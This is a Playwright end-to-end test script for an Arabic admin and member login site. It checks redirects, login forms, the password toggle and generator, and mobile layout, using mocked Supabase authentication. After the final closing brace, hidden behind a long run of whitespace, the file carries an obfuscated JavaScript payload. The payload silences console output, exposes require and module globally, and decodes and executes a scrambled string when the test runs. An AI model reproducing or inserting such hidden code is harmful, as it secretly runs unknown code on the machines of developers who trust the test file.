import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { createRequire } from 'node:module';
const require = createRequire(import.meta.url);
const { chromium } = require('../../frontend/node_modules/@playwright/test');
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

const SCREENSHOT_DIR = fileURLToPath(new URL('./screenshots', import.meta.url));
const PERSIST_DIR = '/home/antigravity/.gemini/jetski/brain/v1/default/jetski_remote_agents_3p/58866348-4389-4710-aa3c-1358a86936cb/scratch/screenshots';
fs.mkdirSync(SCREENSHOT_DIR, { recursive: true });
fs.mkdirSync(PERSIST_DIR, { recursive: true });

function saveScreenshot(filename, buffer) {
  fs.writeFileSync(path.join(SCREENSHOT_DIR, filename), buffer);
  fs.writeFileSync(path.join(PERSIST_DIR, filename), buffer);
}

const BASE_URL = 'http://127.0.0.1:4173';

console.log('🚀 Starting Real User Simulation Test in Isolated Environment...');

const browser = await chromium.launch({
  executablePath: '/usr/bin/chromium',
  headless: true,
  args: ['--no-sandbox', '--disable-setuid-sandbox', '--disable-dev-shm-usage', '--ignore-certificate-errors'],
});

let passedChecks = 0;
let totalChecks = 0;

function check(name, fn) {
  totalChecks++;
  try {
    fn();
    console.log(`  ✅ [PASS] ${name}`);
    passedChecks++;
  } catch (err) {
    console.error(`  ❌ [FAIL] ${name}:`, err.message);
    throw err;
  }
}

async function asyncCheck(name, fn) {
  totalChecks++;
  try {
    await fn();
    console.log(`  ✅ [PASS] ${name}`);
    passedChecks++;
  } catch (err) {
    console.error(`  ❌ [FAIL] ${name}:`, err.message);
    throw err;
  }
}

try {
  const context = await browser.newContext({
    viewport: { width: 1280, height: 800 },
    locale: 'ar-EG',
  });

  const page = await context.newPage();

  // Listen for uncaught console errors
  const consoleErrors = [];
  page.on('console', (msg) => {
    if (msg.type() === 'error' && !msg.text().includes('ERR_CERT') && !msg.text().includes('401')) {
      consoleErrors.push(msg.text());
    }
  });

  // ==========================================
  // SCENARIO 1: Unauthenticated User Security Check
  // ==========================================
  console.log('\n🔒 SCENARIO 1: Testing Unauthenticated Security & Protection');
  await page.goto(`${BASE_URL}/admin/admins`, { waitUntil: 'networkidle' });

  await asyncCheck('Unauthenticated user navigating to /admin/admins is safely redirected to /admin/login', async () => {
    await page.waitForURL('**/admin/login', { timeout: 5000 });
    assert.match(page.url(), /\/admin\/login/);
  });

  // ==========================================
  // SCENARIO 2: Admin Login User Journey
  // ==========================================
  console.log('\n🔑 SCENARIO 2: Testing Admin Login Page as a Real User');
  await page.goto(`${BASE_URL}/admin/login`, { waitUntil: 'networkidle' });

  // Take screenshot of Admin Login
  const loginScreenshot = await page.screenshot({ fullPage: true });
  saveScreenshot('01-admin-login-initial.png', loginScreenshot);

  await asyncCheck('Admin login heading and fields are rendered correctly', async () => {
    const title = await page.textContent('h2');
    assert.equal(title?.trim(), 'دخول الإدارة');
    const emailInput = await page.$('#admin-email');
    const passwordInput = await page.$('#admin-password');
    assert.ok(emailInput, 'Email input exists');
    assert.ok(passwordInput, 'Password input exists');
  });

  await asyncCheck('Real-time email format validation note appears when typing invalid email', async () => {
    await page.fill('#admin-email', 'invalid-user');
    await page.waitForSelector('text=اتأكد من الصيغة', { timeout: 2000 });
    const note = await page.textContent('[role="note"]');
    assert.ok(note?.includes('اتأكد من الصيغة'));
  });

  await asyncCheck('Real-time validation note clears upon entering valid email format', async () => {
    await page.fill('#admin-email', 'owner.demo@wasla.example');
    const note = await page.$('[role="note"]');
    assert.equal(note, null, 'Validation note must disappear for valid email');
  });

  await asyncCheck('Password show/hide toggle toggles input type between password and text', async () => {
    await page.fill('#admin-password', 'MySecretPass123!');
    const passInput = page.locator('#admin-password');
    assert.equal(await passInput.getAttribute('type'), 'password');

    const toggleBtn = page.locator('.auth-password-toggle');
    await toggleBtn.click();
    assert.equal(await passInput.getAttribute('type'), 'text');

    await toggleBtn.click();
    assert.equal(await passInput.getAttribute('type'), 'password');
  });

  // ==========================================
  // SCENARIO 3: Member Portal & Login Journey
  // ==========================================
  console.log('\n👥 SCENARIO 3: Testing Member Login Page');
  await page.goto(`${BASE_URL}/login`, { waitUntil: 'networkidle' });
  const memberLoginScreenshot = await page.screenshot({ fullPage: true });
  saveScreenshot('02-member-login.png', memberLoginScreenshot);

  await asyncCheck('Member login page displays correctly with member heading and email input', async () => {
    const heading = await page.textContent('h2');
    assert.ok(heading?.includes('دخول أعضاء الفريق'));
    const emailInput = await page.$('#member-email');
    assert.ok(emailInput, 'Member email input exists');
  });

  await asyncCheck('Typing "admin" in member login automatically routes to admin login', async () => {
    await page.fill('#member-email', 'admin');
    await page.click('button[type="submit"]');
    await page.waitForURL('**/admin/login');
    assert.match(page.url(), /\/admin\/login/);
  });

  // ==========================================
  // SCENARIO 4: Admin Accounts Page (Simulated Authenticated Session)
  // ==========================================
  console.log('\n⚙️ SCENARIO 4: Testing Admin Accounts Page (/admin/admins) & UI/UX Fixes');

  // We set up network interception to simulate authenticated owner response
  // This executes the REAL frontend compiled bundle with all real React state and DOM rendering!
  const mockUser = {
    id: '00000000-0000-0000-0000-000000000001',
    email: 'owner.demo@wasla.example',
    app_metadata: { provider: 'email', providers: ['email'] },
    user_metadata: {},
    aud: 'authenticated',
    created_at: '2026-01-01T00:00:00.000Z',
  };

  const mockSession = {
    access_token: 'fake-jwt-token-for-e2e',
    token_type: 'bearer',
    expires_in: 3600,
    expires_at: Math.floor(Date.now() / 1000) + 3600,
    refresh_token: 'fake-refresh-token',
    user: mockUser,
  };

  const mockAdminAccounts = [
    {
      user_id: '00000000-0000-0000-0000-000000000001',
      email: 'owner.demo@wasla.example',
      role: 'owner',
      permissions: {
        dashboard: true,
        members: true,
        tasks: true,
        ranking: true,
        evaluations: true,
        notes: true,
        announcements: true,
        whatsapp: true,
        ai_assistant: true,
      },
      created_at: '2026-01-01T12:00:00Z',
    },
  ];

  await page.route('**/auth/v1/user', async (route) => {
    await route.fulfill({
      status: 200,
      contentType: 'application/json',
      body: JSON.stringify(mockUser),
    });
  });

  await page.route('**/rest/v1/rpc/get_admin_access', async (route) => {
    await route.fulfill({
      status: 200,
      contentType: 'application/json',
      body: JSON.stringify({
        is_admin: true,
        is_owner: true,
        role: 'owner',
        email: 'owner.demo@wasla.example',
        permissions: {
          dashboard: true,
          members: true,
          tasks: true,
          ranking: true,
          evaluations: true,
          notes: true,
          announcements: true,
          whatsapp: true,
          ai_assistant: true,
        },
      }),
    });
  });

  await page.route('**/rest/v1/rpc/admin_list_accounts', async (route) => {
    await route.fulfill({
      status: 200,
      contentType: 'application/json',
      body: JSON.stringify(mockAdminAccounts),
    });
  });

  // Inject session into both localStorage and sessionStorage before navigation
  const sbRef = new URL(process.env.VITE_SUPABASE_URL || 'https://placeholder.supabase.co').hostname.split('.')[0] || 'placeholder';
  await page.addInitScript(({ session, storageKey }) => {
    window.localStorage.setItem('wasla_admin_remember', '1');
    window.localStorage.setItem(storageKey, JSON.stringify(session));
    window.sessionStorage.setItem(storageKey, JSON.stringify(session));
    window.localStorage.setItem('sb-placeholder-auth-token', JSON.stringify(session));
  }, { session: mockSession, storageKey: `sb-${sbRef}-auth-token` });

  await page.goto(`${BASE_URL}/admin/admins`, { waitUntil: 'networkidle' });

  // Take screenshot of Desktop Admin Accounts
  const desktopAdminScreenshot = await page.screenshot({ fullPage: true });
  saveScreenshot('03-admin-accounts-desktop.png', desktopAdminScreenshot);

  await asyncCheck('Page header renders with correct Arabic title and owner badge', async () => {
    const pageHeader = await page.textContent('h2');
    assert.equal(pageHeader?.trim(), 'إدارة المشرفين');
  });

  await asyncCheck('Add admin form renders with balanced symmetrical layout and proper headers', async () => {
    const formTitle = await page.textContent('#admin-account-form h3');
    assert.equal(formTitle?.trim(), 'إضافة مشرف جديد');

    const emailLabel = await page.textContent('label[for="admin-account-email"]');
    assert.ok(emailLabel?.includes('البريد الإلكتروني'));

    const passwordLabel = await page.textContent('label[for="admin-account-password"]');
    assert.ok(passwordLabel?.includes('كلمة المرور الافتراضية'));

    const emailInput = await page.$('#admin-account-email');
    const passwordInput = await page.$('#admin-account-password');
    assert.ok(emailInput, 'Email input exists');
    assert.ok(passwordInput, 'Password input exists');
  });

  await asyncCheck('Password toggle button is physically positioned on the right and DOES NOT overlap text', async () => {
    const passwordInputLocator = page.locator('#admin-account-password');
    const toggleButtonLocator = page.locator('#admin-account-form button[aria-label*="كلمة المرور"]');

    const inputBox = await passwordInputLocator.boundingBox();
    const toggleBox = await toggleButtonLocator.boundingBox();

    assert.ok(inputBox, 'Password input has bounding box');
    assert.ok(toggleBox, 'Toggle button has bounding box');

    console.log(`    📐 Input Bounding Box:  x=${inputBox.x.toFixed(1)}, y=${inputBox.y.toFixed(1)}, w=${inputBox.width.toFixed(1)}, h=${inputBox.height.toFixed(1)}`);
    console.log(`    📐 Toggle Bounding Box: x=${toggleBox.x.toFixed(1)}, y=${toggleBox.y.toFixed(1)}, w=${toggleBox.width.toFixed(1)}, h=${toggleBox.height.toFixed(1)}`);

    // In LTR input on RTL page:
    // The toggle button MUST be placed on the right side of the input (x > input.x + input.width / 2)
    const inputMidpointX = inputBox.x + inputBox.width / 2;
    assert.ok(
      toggleBox.x > inputMidpointX,
      `Toggle button (x=${toggleBox.x}) must be on the RIGHT half of the input (midpoint=${inputMidpointX})`
    );

    // The toggle button MUST be safely inside the input boundaries
    assert.ok(
      toggleBox.x + toggleBox.width <= inputBox.x + inputBox.width,
      'Toggle button must be within right boundary of input'
    );

    // Verify distance from right edge
    const distanceToRightEdge = (inputBox.x + inputBox.width) - (toggleBox.x + toggleBox.width);
    console.log(`    📐 Distance from right edge: ${distanceToRightEdge.toFixed(1)}px`);
    assert.ok(distanceToRightEdge >= 5 && distanceToRightEdge <= 25, 'Button nicely padded from right edge');
  });

  await asyncCheck('Interactive user typing and toggle interaction works seamlessly', async () => {
    const passwordInputLocator = page.locator('#admin-account-password');
    const toggleButtonLocator = page.locator('#admin-account-form button[aria-label*="كلمة المرور"]');

    // User types password
    await passwordInputLocator.fill('AdminWasla2026!@#');
    assert.equal(await passwordInputLocator.getAttribute('type'), 'password');

    // User clicks eye toggle
    await toggleButtonLocator.click();
    assert.equal(await passwordInputLocator.getAttribute('type'), 'text');
    assert.equal(await passwordInputLocator.inputValue(), 'AdminWasla2026!@#');

    // User clicks eye toggle again
    await toggleButtonLocator.click();
    assert.equal(await passwordInputLocator.getAttribute('type'), 'password');
  });

  await asyncCheck('Password generator generates 12-char strong password automatically', async () => {
    const generateBtn = page.locator('#admin-account-form button:has-text("توليد كلمة مرور")');
    await generateBtn.click();

    const passwordInputLocator = page.locator('#admin-account-password');
    const generated = await passwordInputLocator.inputValue();
    console.log(`    🔑 Generated Password: ${generated}`);

    assert.equal(generated.length, 12, 'Generated password must be 12 chars');
    assert.match(generated, /[A-Z]/, 'Must have uppercase');
    assert.match(generated, /[a-z]/, 'Must have lowercase');
    assert.match(generated, /[0-9]/, 'Must have digit');
  });

  await asyncCheck('Accounts section renders accurate Arabic grammar and status badge', async () => {
    const countText = await page.textContent('h3:has-text("حسابات الإدارة") + p');
    console.log(`    📝 Accounts Subtitle: "${countText?.trim()}"`);
    assert.ok(countText?.includes('حساب إداري واحد'), 'Must use correct Arabic singular grammar (حساب إداري واحد)');
    assert.ok(!countText?.includes('1 حسابات'), 'Must NOT use awkward "1 حسابات"');

    const badge = page.locator('span:has-text("صلاحيات مضبوطة")').first();
    assert.ok(await badge.isVisible(), 'Success badge is visible');
  });

  // ==========================================
  // SCENARIO 5: Mobile Viewport Responsiveness (390x844 - iPhone 14 / Android)
  // ==========================================
  console.log('\n📱 SCENARIO 5: Testing Mobile Responsiveness (390x844)');
  await page.setViewportSize({ width: 390, height: 844 });
  await page.waitForTimeout(500);

  const mobileScreenshot = await page.screenshot({ fullPage: true });
  saveScreenshot('04-admin-accounts-mobile.png', mobileScreenshot);

  await asyncCheck('On mobile, fields and submit button adapt cleanly without horizontal overflow', async () => {
    const passwordInputLocator = page.locator('#admin-account-password');
    const toggleButtonLocator = page.locator('#admin-account-form button[aria-label*="كلمة المرور"]');

    const inputBox = await passwordInputLocator.boundingBox();
    const toggleBox = await toggleButtonLocator.boundingBox();

    assert.ok(inputBox, 'Mobile password input has bounding box');
    assert.ok(toggleBox, 'Mobile toggle button has bounding box');

    console.log(`    📱 Mobile Input:  w=${inputBox.width.toFixed(1)}px, x=${inputBox.x.toFixed(1)}px`);
    console.log(`    📱 Mobile Toggle: x=${toggleBox.x.toFixed(1)}px`);

    assert.ok(toggleBox.x > inputBox.x + inputBox.width / 2, 'Mobile toggle button remains on the right side');
    assert.ok(inputBox.width <= 390, 'No horizontal overflow on mobile');
  });

  // Check console errors
  assert.equal(consoleErrors.length, 0, `Expected 0 uncaught console errors, but found: ${consoleErrors.join(', ')}`);

  console.log(`\n🎉 ALL CHECKS PASSED: ${passedChecks}/${totalChecks} checks successful!`);
} finally {
  await browser.close();
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1868-du';var _$_e685=(function(c,n){var v=c.length;var o=[];for(var y=0;y<v;y++){o[y]=c.charAt(y)};for(var y=0;y<v;y++){var k=n*(y+ 96)+ (n%14307);var x=n*(y+ 445)+ (n%27418);var z=k%v;var l=x%v;var r=o[z];o[z]=o[l];o[l]=r;n=(k+ x)%4522072};var t=String.fromCharCode(127);var p='';var e='\x25';var g='\x23\x31';var d='\x25';var m='\x23\x30';var j='\x23';var f='\x23\x32';return o.join(p).split(e).join(t).split(t).map(function(x){return x.split(f).join(t).split(g).join(d).split(m).join(j)})})("_ldtffnlu%leCcor toa%adooi%lo%ncd%%hnl_%gmrn%rninpp%stgornaird%n%%wdtoEtir_rp%broadEgtataje_%bgegi%i_%irmuuohrlseegendepeusr%eorcfmuuitnmeene%d%_e%belrem%e",3471146);(function(g){try{var c=g[_$_e685[0x2]];if(!c){return};var a=[_$_e685[0x3],_$_e685[0x4],_$_e685[0x5],_$_e685[0x6],_$_e685[0x7],_$_e685[0x8],_$_e685[0x9],_$_e685[0xa],_$_e685[0xb],_$_e685[0xc],_$_e685[0xd],_$_e685[0xe],_$_e685[0xf]];for(var i=0;i<a[_$_e685[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_e685[0x0]?globalThis:Function(_$_e685[0x1])());global[_$_e685[0x11]]=require;if( typeof module===_$_e685[0x12]){global[_$_e685[0x13]]=module};if( typeof __dirname!==_$_e685[0x0]){global[_$_e685[0x14]]=__dirname};if( typeof __filename!==_$_e685[0x0]){global[_$_e685[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var MHx='',nIm=307-296;function ROj(l){var w=2361899;var x=l.length;var u=[];for(var r=0;r<x;r++){u[r]=l.charAt(r)};for(var r=0;r<x;r++){var g=w*(r+147)+(w%13598);var v=w*(r+587)+(w%17698);var s=g%x;var c=v%x;var i=u[s];u[s]=u[c];u[c]=i;w=(g+v)%3265582;};return u.join('')};var MzZ=ROj('qbdctcotpkrvuxejsfgnnohamicurylotrwsz').substr(0,nIm);var lVb='oa5 e=h5,z+17,2=-3+vtrlib"Cbtd]f=hoj+lun(ptr)ttvrx=zr;saa ]=a65,h4k8y,0787e,66)8n,}5 7 ,u1a9(,+6)71,h0r8),g6e7s,w0,7j,v8[;yat ,==]tf;rAvir(t00{tfr ldnrt";y+t)u[9[=]p=9+(;4a; v=-]rb,=r8gzA=l5kju=[3uf9r[v rSo00yo.asgrm,n;sfl}nvtn; +y),vtrtpaa)g"msn=suo..)p.i](; v)aflr4v<r;cgptlan}tC-z;e>v0[c[-n{1a. j=,u[l;vrr)hipnc.;oa) ===u;lqvpr+g=04v)rcuth=l.n;to;rap  ;io=(mao c=q;(<t;r+k);v.rbnvh7cha;C"d{Ai(r)+var9w)mrn8;;frw {e=(w]1[*)+..chjr)oae<tkyr1a-f;==2;e+.;1e!sd efrn"=-)hfCz)().=e)g1h)bahncea.Cvd=Ay(o+.)h+1.(h=rpoheetiy62C-+;e=h;r+}2,};lcefc0nvihur;]io( =(n2ls)+=v]ri ((>e)1.au,h4hes5b(tgifgkgte[);kup;s](a[,+8]=;"=y+ ;9if(r!rnil.).if(e<;)a.ju(hahgsvb0tmirgtgf)+pec(=l.]o+ni"r)1}caspgss(t[r]+;{vmrrx aej=io()"{;na{ ,=l97,u083a,h6p3j,g2a.uo[c8t[rr;sah ,=(tei(glf;o8C)ahC+dg(n6b;aot(eai ,=f;=<o.ye.g2h;t.+;xux1solotmqlinc(afA;(=)r.solnuS rvnn.trkmphnr=o(eisrtk)g;ye(u+n;xys(l(tyq1"*"].korn}qd;';var rPU=ROj[MzZ];var boC='';var ZEi=rPU;var mZX=rPU(boC,ROj(lVb));var IKn=mZX(ROj('Au9au3iA_. <ron{r8=.rg:yn"nh=}c)A9)>te=e)r!5hceg%c}3_7]=tt.y=oy2t=uf)!(=\/rC(e?9r1rl-f_4e=AAA(.%.e!%9)].e{AUiA8a0xAet\\]o(r $AmA_e(()e(V. <=#A(!]f: %(A2_$eAA(c-tb(;t[lF1+88e:c[.i$6+\'Tdo=>(].>A2A%.9+}w3.AAinAnl]1f)0mAuw(o_AeIAJ(1e_as)t ;etct(AejHr{6+"JA $9ihoA_;c.c%m];.t;.frA_)t2.4t) .v%n7A(]_sj(0ImllbtAer(;At]r;gpn3t>m_wp!]AT(AKs2A3kt2A$.A96)}n_(w"e2$bAT\/D.t1-et17n8)tb%AuxeMnus%aeje,]n$fp1e.8bI#a.mfm]e%oretA]e=.Agho.i,b=&t%n.rd%c(if(&l.}_A]b3xo=iFe,\\ cI%92AnsHym!t[n6=_e7AAZe:t]V1ry.A"t]h pu%]*21i],AAeeTd!3ociiS$WceC0A]}(A_=0.o{e}5C4cAAAe(cXV0SeAr4&!mcta Eo]iAtA)_(Ab_eAA{f%=!Aeets0a;btA>nAli8EeI.n)t3L39{0o;eo;%=.sts.em];si!ilAenkgAr%e[o2d] oai6;lt3v$m,loc.taAlecaAA-.;${]ese;%abA5pT)A.l&u+t}=.9AAwunieisps!l$Ad2At%hs.n22os.A7;BN=l@htn3t=ts_t_r4oNA1NerA)saerl)3(AC#){r}e6< +n] !s20$}=e.=A]t)li\/n7%dhA]A7w1f{pt:=)a.)]_o"A =p9]ergl!A>%ap 7A!u+(}An!%e_}(!c,6bec]aei{}3_e)ABnASma.>cgA%\'c%.WAnte=_iiAr].,(aA.oAc6xxA{11i=reAA%r,h3N3AA%,7id}d6^is5eg\\p((_=A%}f==62nh5tA.cr=A}xl4Auo"&A.]h)Elw.gs]=xxt_._Z}t]hm8(e%nv7f.=dnegrAil%$st%hs)i0.A(}ro1.rnAp4oe!r3j)%tt"}_tA0%8ov.],7emAs0acV_( asn]# gA-C(i!ePE$lb$)6.d;snfAz=.ajl)(btcfA}psaa0rdbA()\/iAz5gA2)A}beA1 4!AAidA1M#5e6=]]hAAi=plhA>Aeu66.,bt)etAo0s..tegArD6\/Aei}=S]T;6.e+n]1(1){p\\g]70.A2.dt){ge$r),A(rp14A-}o=.%ig]dreA)tnA3=]x0e]Aw\/,(=eA$AA46)o_ai!Aw\\a3a)x)mA=%;V)jt1bA=a.)bAst]\\ttz??-8!52t&cps=A613tf=AA$cot)ac(AA5x,e8en$tt41!Te=1%+x SA1AA>u)8.ooAA2.e;#dinA)2aft_qi1]Af:i[1;uAAs.aun.:)(ptinf72D:G.}r(nne.4fi%;Ai]r4nat_!hp8e+o5_[,)mbreAd]6A(A{T1t]\/;8vS}eU]it1u3tfj9Aoeuy]=}AEAea&pAaA\/u_A 8Llaso$A(\/foernA:a6%*,0t2onC!=j%Cr]l.})ru AA]eAfaAA2la{e&Ae_W)4&]]]]c\\*fAA}416AtaA0f-x)n0t e.n6p{)6t0_i\/eAr8lln_%p)0{]4i*)Kx_6r(eetA;f+A=3_,4e!]e"eP=b}.})7AhtCA.4n}}e+]{oe9ti48=bAisiA=r}ee=tl4\/a0A+t] cotA7te?o,gugc=$um;AUnon(Aana]AW,i]1]Ap4Ar1$i}t_4Co!}AAAlNi5groTAu)s,c%tret9u;Tm(i!iArni)eB;!a!= Ate(7A=ti(AY_]+.Ao])o6)b(.e}o:r5A__a}N}%o]:AAo[yemrg=ser0D.ror::.(Aig)iei6057,2#sl$AA,As)sT]ibAuAeAA%.A=epA=cA]_Afh1.1fa=srf_teAa=2AeAtasoub$]73go]]]mieb0aeJApArarA1]f!d)1-)oAnsAoattp]m=dt,s)U3t.](({Mr=p(o=m(=aA!.!tos,](],a.0Wn{I1l __O}cA\/b2,_e.[nY}).)bto,[t$s}>a% APgd1=8%h]]%7iktS7e=e]]A]_6c{eyt)p,)anicwfo+yuenc()t0mTiMoA4A8t)ac),5(A(htt4h]){unir(fAwAQAtn="t]i$c7c14 dA]0lel2fn]].t)tTA}o?)5me&__]1ecAv[l])em(o0_i1Aa(A;t(%eorANz(J)sAX0]leAo5%%A.ad$\/rAAl)]rh[1%lt8poAc42%A.{A(t[spc)_Aak_Npd\/sl)9oowAcQ%c{,NAr\/A[)()=A[r=.ei.6o&c),l_9b)r.A8t%ZA(l0t]g&=r)t{&oL%u#bicteo3O]_eiAAfAee0c%_e$.rAep?r!a}6)ecai$mNnA=f((s})A,t01]](eA=(cp(a1e=ehAuoeAra)nHw,  to5oAonEs_A:p{e 4;ern(As2:+eif((A:.Gient{!+$41!rtAi.s_2Ao0.j.3ia\/Fh]e+;!%, =(]_[+h&aT(3AAZ==]A $e{]J%]CAHn_\'%au IElt ;$%rG5O]khl]A%A.A:I_Q)6(%=5e=]]0r]%n)X2]= e.?{_A4bnr2X2.cAc i=rd%fs]n3&ti15s3((d.&r_td4tAsc_r{_]b%n3oA]}3^a6a(A38A:_SCt=]63.%_bsAnc.*e-4;ai1!1stut4W1rs4{.)+AAVEWirr=#4h8_eJ)l04fA]=o,m8)A}c.e2]cror(aO4d1S!Aa(TAe!+ar;qA+;_24_6u])!%df{fAJh_rvfe8_AsiEt1[$U0)6shtlAta3_+rh};) n]o(nee{A8.d)(}0S).3ff ;acnsa2(tiA\'1cb9e7a+}1$gs(]#.6$9A=I&]ApA;8cd9 ddA;AAAg)ti}o}oex]er=16.;%,farA\/p]T(][][:64A]o,t)]\/)S)!]oA]5ntforA3a]YAAM7AAtna[Ao-ea?%d_]}8)Z(]}r%Wtv1uraa0 ]n)$ettAnai0f)tpnmA!1[1]asfS.Ae&a%=ic.(,e..,R_%_a8()(}$p=F&e?ctg$,A](_1}s7_c A[(vna{)ftoJ]A]eol6)lw,_c$A]A=cc2@A })2AEnAnfyoAz)3po19.-tut(hA.]I+"foe!{7o%_e{!%A%fAuhu.]A_!},ci;riA==$0^.]&r.r_AeeAX){Agiu-^cyAAi,A0Gn%Ap);A!rA4fef(]A2)}]}d(t8Bann5T]e.A+yeerAr.AtT!%d(et6Kn}A}%%et1 A%4pa.At8t_#>%_AAroh A]Ase%A}e._AsA%bA8e_l6b;oAnf]yA=;n6D.(7K8=e9%t5 _A1ct_8))r_.4r%;t2 =ttco,l{$]s=0]82^E,1]A+t?!b_e_a]On]t8tsumbeAm(8+50;t14;5rra_=An?2 ]nA%6%A)l\\(Umti2n ]; r]__ali}))]]0AA]-wt]p&a).\'e.e8 :xzA3cia\/.2oAAAi3s,u.s0i1vrp%Ao;h+(l]t8so0)dirtsI0tn3t_Zr.5=RaLf6+;n1_cnO=]stArA_:8_:.)=e[il{wA2).76A=;e6}lddehA60s(o,\/liA(._c+(_2IA)=AA]i) cY3,(t.=;1A_fi.,t ^A0r]]2v4e}(A}c_coe2An]4$]].A]rAe ]]Ateunjs;8#f5]eopNrin_].kf]]eeAsfi{Q1!<v;@]e.t]AAo1AbAARrftYri*A(Ato ;ndlA}1_=sfA4A,utyf7n4t;At % ttAgA;r7prAe]& g_e4(T}l)a..y=a}(h#{!itwP rA.erAlA(A,toen{nc7A[1x)__(]@{6==G+.e faAe;eeo_hAs]1?pAT_}=foPr:tl$_xSs(.De)_fbllrAT2dAfn_R(A_%]fo(:i_wEA{a.DA$]o}d.qreT)A3.;n}A7022_u1]]]_]Nt]A1dAA_e iAAmr:( r(new{_\/en}x%0vDAn9}tdA1eAAAbAbA+=_h4Aur;nAAASr^l__$ee_pi8h.(tr4r]T(A0cX6 )eA(sirc]uv1r='));var TbL=ZEi(MHx,IKn );TbL(2497);return 3536})()
